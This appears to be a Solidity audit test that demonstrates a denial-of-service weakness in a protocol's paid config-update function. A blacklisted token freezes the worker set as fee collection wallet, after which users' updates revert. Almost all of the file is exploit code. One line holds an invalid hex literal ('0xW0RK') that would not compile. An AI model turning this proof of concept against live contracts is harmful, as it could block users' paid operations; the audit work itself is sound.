// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract BlacklistToken_9120_L07_r1 {
    mapping(address => uint256) public balances;
    mapping(address => mapping(address => uint256)) public allowed;
    mapping(address => bool) public blacklisted;

    function mint(address to, uint256 a) external { balances[to] += a; }
    function approve(address s, uint256 a) external returns (bool) { allowed[msg.sender][s] = a; return true; }
    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        require(!blacklisted[f] && !blacklisted[t], "blacklisted");
        require(balances[f] >= a, "balance");
        require(allowed[f][msg.sender] >= a, "allowance");
        balances[f] -= a; balances[t] += a; allowed[f][msg.sender] -= a;
        return true;
    }
    function blacklist(address a) external { blacklisted[a] = true; }
}

contract Exploit_9120_L07_r1 is ExhibitHarness {
    BlacklistToken_9120_L07_r1 token;
    address user = vm.addr(0xB0B);
    address worker = vm.addr(0xW0RK); // placeholder replaced below

    function _setupProtocol() internal {
        token = new BlacklistToken_9120_L07_r1();
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 10e18);
        token.mint(user, 1000e18);
        vm.prank(user);
        token.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest() internal returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://app.crestal.network", address(token)
        );
    }

    function exploit() internal override {
        worker = vm.addr(0x1234);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin points fee collection wallet at the worker

        _setupProtocol();
        bytes32 requestID = _createRequest();

        // legitimate worker registers and picks up the open request while clean
        vm.prank(worker);
        blueprint.setWorkerPublicKey("worker-pk");
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        // admin sets the worker as fee collection wallet (fees flow to worker)
        blueprint.setFeeCollectionWalletAddress(worker);

        _victim(user);
        _attacker(worker);
        _protocol(address(blueprint));
        _measureToken(address(token));

        // probe before: owner's paid config update succeeds
        bytes memory data = abi.encodeCall(
            blueprint.updateWorkerDeploymentConfig, (address(token), projectId, requestID, "config-v1")
        );
        vm.prank(user);
        (bool okBefore,) = address(blueprint).call(data);
        _probe("updateConfig", address(blueprint), data);
        assertTrue(okBefore, "probe before failed");

        // attacker (worker) makes a state-changing protocol call mid-lifecycle
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof-1");

        // worker gets blacklisted by the token issuer (Circle freeze / sanctions)
        token.blacklist(worker);

        // probe after: a fresh config update for the same request now reverts
        bytes memory data2 = abi.encodeCall(
            blueprint.updateWorkerDeploymentConfig, (address(token), projectId, requestID, "config-v2")
        );
        vm.prank(user);
        (bool okAfter,) = address(blueprint).call(data2);
        _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "update still worked despite blacklisted fee recipient");
    }
}
